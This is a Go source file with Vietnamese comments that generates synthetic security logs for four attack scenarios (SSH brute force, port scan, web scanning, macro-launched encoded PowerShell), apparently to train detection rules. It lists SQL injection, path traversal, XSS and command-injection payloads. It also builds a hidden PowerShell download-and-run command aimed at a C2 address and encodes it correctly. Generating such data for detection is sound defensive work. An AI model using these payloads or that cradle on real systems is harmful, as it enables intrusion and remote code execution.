package loggen

import (
	"encoding/base64"
	"fmt"
	"math/rand/v2"
	"strings"
	"time"
	"unicode/utf16"
)

// Scenario là một kịch bản tấn công. Build trả về TOÀN BỘ chuỗi bản ghi của
// kịch bản, mỗi bản ghi mang thời điểm tương lai (start + độ lệch). Generator
// giữ chúng trong hàng chờ và chỉ phát ra khi tới giờ, nên tấn công trải ra
// theo thời gian thật, xen lẫn traffic bình thường, giống ngoài đời.
//
// Ở đây Scenario là STRUCT chứa một FUNCTION (Build), không phải interface.
// Hàm trong Go là giá trị hạng nhất (first-class) như trong JS: gán vào biến,
// truyền làm tham số, để trong struct được. Khi mỗi "loại" chỉ khác nhau đúng
// một hàm, cách này gọn hơn khai interface cộng bốn struct rỗng.
type Scenario struct {
	Name  string
	Build func(start time.Time, tenant string, rng *rand.Rand) []Record
}

// DefaultScenarios là bốn kịch bản tấn công kinh điển, mỗi kịch bản ứng với
// một nguồn log. Ngày 15–16 ta viết rule phát hiện cho từng kịch bản.
func DefaultScenarios() []Scenario {
	return []Scenario{
		{Name: "ssh-bruteforce", Build: sshBruteforce},
		{Name: "port-scan", Build: portScan},
		{Name: "web-attack", Build: webAttack},
		{Name: "encoded-powershell", Build: encodedPowershell},
	}
}

// ScenarioByName tìm kịch bản theo tên, dùng cho cờ -scenarios.
// Trả về (giá trị, ok) là "comma ok idiom": thay cho việc trả undefined.
func ScenarioByName(name string) (Scenario, bool) {
	for _, s := range DefaultScenarios() {
		if s.Name == name { // name = "port-scan" ⇒ khớp ở lượt thứ hai
			return s, true // Scenario có Name = "port-scan", ok = true
		}
	}
	return Scenario{}, false // name = "unknown" ⇒ không khớp, ok = false
}

// sshBruteforce: một IP ngoài thử mật khẩu dồn dập vào bastion (≈ 1 lần mỗi
// 0,3–1 giây, 20–40 lần). Với xác suất 1/3 kẻ tấn công ĐOÁN TRÚNG và đăng nhập
// được: đây là chuỗi "brute force thành công", mức nghiêm trọng cao nhất.
// Detector đơn giản chỉ đếm số lần sai; detector tốt phải nối được
// "nhiều lần sai rồi một lần đúng từ cùng IP" (tương quan, ngày 16).
func sshBruteforce(start time.Time, tenant string, rng *rand.Rand) []Record {
	const name = "ssh-bruteforce"
	attacker := externalIP(rng)
	host := hostName(tenant, "bastion", 1+rng.IntN(2))
	users := []string{"root", "admin", "ubuntu", "deploy", "test"}

	attempts := 20 + rng.IntN(21)
	// make([]Record, 0, n): độ dài 0, SỨC CHỨA n. append sau đó không phải cấp
	// phát lại vùng nhớ. Biết trước số phần tử thì nên làm vậy.
	recs := make([]Record, 0, attempts+1)
	t := start
	for range attempts { // Go 1.22+: lặp đúng `attempts` lần, không cần biến đếm
		t = t.Add(time.Duration(300+rng.IntN(700)) * time.Millisecond) // t = 09:00:00, nếu rút 120 ⇒ 09:00:00.420
		recs = append(recs, Record{
			Time: t, Tenant: tenant, Host: host, App: "sshd", PID: 1000 + rng.IntN(60000),
			Facility: FacilityAuthPriv, Severity: SeverityNotice, Kind: KindSSHD, Scenario: name,
			Message: fmt.Sprintf("Failed password for %s from %s port %d ssh2",
				oneOf(rng, users), attacker, ephemeralPort(rng)),
		})
	}

	if rng.IntN(3) == 0 {
		t = t.Add(time.Second)
		recs = append(recs, Record{
			Time: t, Tenant: tenant, Host: host, App: "sshd", PID: 1000 + rng.IntN(60000),
			Facility: FacilityAuthPriv, Severity: SeverityInfo, Kind: KindSSHD, Scenario: name,
			Message: fmt.Sprintf("Accepted password for deploy from %s port %d ssh2", attacker, ephemeralPort(rng)),
		})
	}
	return recs
}

// portScan: một IP ngoài gõ cửa hàng chục cổng của cùng một máy trong vài
// giây (kiểu nmap SYN scan). Mỗi gói bị firewall chặn và ghi log.
// Dấu hiệu: nhiều dpt KHÁC NHAU, cùng src, cùng dst, trong cửa sổ thời gian ngắn.
func portScan(start time.Time, tenant string, rng *rand.Rand) []Record {
	attacker := externalIP(rng)
	target := "10.0.0." + fmt.Sprint(1+rng.IntN(20))
	host := hostName(tenant, "fw", 1)

	// Thứ tự cổng ngẫu nhiên (nmap mặc định cũng xáo trộn), lấy 30–60 cổng.
	ports := []int{
		21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995,
		1433, 1521, 1723, 2049, 3306, 3389, 5432, 5900, 6379, 8000, 8080, 8443, 9200, 11211, 27017,
		5000, 5601, 6443, 7001, 8081, 8888, 9000, 9090, 9300, 10250, 15672, 2375, 2181, 4369, 50000,
		161, 389, 636, 873, 1080, 1883, 2222, 3000, 4444, 5672, 5985, 6000, 7077, 8009, 9092,
	}
	rng.Shuffle(len(ports), func(i, j int) { ports[i], ports[j] = ports[j], ports[i] })
	n := 30 + rng.IntN(31)

	recs := make([]Record, 0, n)
	t := start
	for _, dpt := range ports[:n] { // ports[:n] là slice con: n phần tử đầu, KHÔNG sao chép
		t = t.Add(time.Duration(20+rng.IntN(80)) * time.Millisecond) // t = 09:00:00, nếu rút 10 ⇒ 09:00:00.030
		r := firewallRecord(tenant, host, cefEvent{
			time: t, sigID: "200", name: "traffic denied", severity: 3, action: "deny",
			src: attacker, spt: ephemeralPort(rng), dst: target, dpt: dpt, proto: "TCP",
		})
		r.Scenario = "port-scan"
		recs = append(recs, r) // lượt đầu: [] ⇒ [r], phần tử đầu mang Time = 09:00:00.030
	}
	return recs
}

// webAttack: công cụ quét tự động (kiểu sqlmap, nikto) gửi payload SQL
// injection, path traversal, XSS vào web. Phần lớn bị chặn (403) hoặc không
// tồn tại (404), vài cái làm server lỗi (500). Một 500 sau payload SQLi là dấu
// hiệu đáng lo: có thể câu SQL đã bị chèn vào thật.
func webAttack(start time.Time, tenant string, rng *rand.Rand) []Record {
	attacker := externalIP(rng)
	host := hostName(tenant, "web", 1+rng.IntN(3))
	ua := oneOf(rng, []string{
		"sqlmap/1.8.11#stable (https://sqlmap.org)",
		"Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:007474)",
		"Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))",
	})
	payloads := []string{
		"/products?id=1'%20OR%20'1'='1",
		"/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users--",
		"/api/products?category=phone';DROP%20TABLE%20orders;--",
		"/static/../../../../etc/passwd",
		"/download?file=..%2F..%2F..%2Fetc%2Fshadow",
		"/search?q=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E",
		"/.env",
		"/.git/config",
		"/wp-login.php",
		"/phpmyadmin/index.php",
		"/actuator/env",
		"/cgi-bin/;cat%20/etc/passwd",
	}

	n := 15 + rng.IntN(16)
	recs := make([]Record, 0, n)
	t := start
	for range n {
		t = t.Add(time.Duration(100+rng.IntN(400)) * time.Millisecond) // t = 09:00:00, nếu rút 50 ⇒ 09:00:00.150
		status, bytes := 404, 153
		switch k := rng.IntN(10); {
		case k < 5:
			status, bytes = 403, 162
		case k == 9:
			status, bytes = 500, 0
		}
		recs = append(recs, Record{
			Time: t, Tenant: tenant, Host: host, App: "nginx",
			Facility: FacilityLocal7, Severity: SeverityInfo, Kind: KindNginx, Scenario: "web-attack",
			Message: nginxLine(t, attacker, "GET", oneOf(rng, payloads), status, bytes, "-", ua),
		})
	}
	return recs
}

// encodedPowershell: kịch bản mã độc phổ biến nhất trên Windows. Người dùng mở
// file Word có macro ⇒ WINWORD.EXE sinh ra powershell.exe chạy lệnh được mã
// hoá base64 (-enc) để né kiểm tra ⇒ powershell kết nối ra Internet tải mã độc
// tầng hai (Event ID 3).
// Dấu hiệu: tiến trình cha là ứng dụng Office, tiến trình con là shell, tham số
// có -enc/-EncodedCommand và -w hidden.
func encodedPowershell(start time.Time, tenant string, rng *rand.Rand) []Record {
	host := winHost(tenant, rng)
	user := oneOf(rng, winUsers)
	c2 := externalIP(rng) // C2: máy chủ điều khiển của kẻ tấn công
	pid := 1000 + rng.IntN(30000)

	script := fmt.Sprintf("IEX (New-Object Net.WebClient).DownloadString('http://%s/a.ps1')", c2)
	cmd := `powershell.exe -nop -w hidden -enc ` + encodePowershell(script)

	t1 := start.Add(time.Duration(200+rng.IntN(800)) * time.Millisecond)
	proc := sysmonRecord(t1, tenant, host, sysmonEvent{
		SourceName:        "Microsoft-Windows-Sysmon",
		Hostname:          host,
		EventID:           1,
		ProcessID:         pid,
		Image:             `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`,
		CommandLine:       cmd,
		User:              strings.ToUpper(tenant) + `\` + user,
		ParentImage:       `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`,
		ParentCommandLine: fmt.Sprintf(`"WINWORD.EXE" /n "C:\Users\%s\Downloads\hoa-don-thang-11.docm"`, user),
		Hashes:            "SHA256=" + fakeHex(rng, 64),
	})
	proc.Scenario = "encoded-powershell"

	t2 := t1.Add(time.Duration(500+rng.IntN(1500)) * time.Millisecond)
	conn := sysmonRecord(t2, tenant, host, sysmonEvent{
		SourceName:      "Microsoft-Windows-Sysmon",
		Hostname:        host,
		EventID:         3,
		ProcessID:       pid,
		Image:           `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`,
		User:            strings.ToUpper(tenant) + `\` + user,
		Protocol:        "tcp",
		SourceIP:        internalIP(rng),
		SourcePort:      ephemeralPort(rng),
		DestinationIP:   c2,
		DestinationPort: 80,
	})
	conn.Scenario = "encoded-powershell"

	return []Record{proc, conn}
}

// encodePowershell mã hoá giống `powershell -EncodedCommand`: chuỗi được đổi
// sang UTF-16LE rồi base64. Chi tiết UTF-16LE hay bị bỏ sót: base64 thẳng chuỗi
// UTF-8 thì PowerShell không chạy được. Analyst SOC giải mã bằng cách ngược lại.
func encodePowershell(s string) string {
	u := utf16.Encode([]rune(s)) // []rune: chuỗi tách thành từng ký tự Unicode
	b := make([]byte, 0, len(u)*2)
	for _, c := range u {
		b = append(b, byte(c), byte(c>>8)) //nolint:gosec // G115: cố ý cắt; little-endian, byte thấp trước
	}
	return base64.StdEncoding.EncodeToString(b)
}
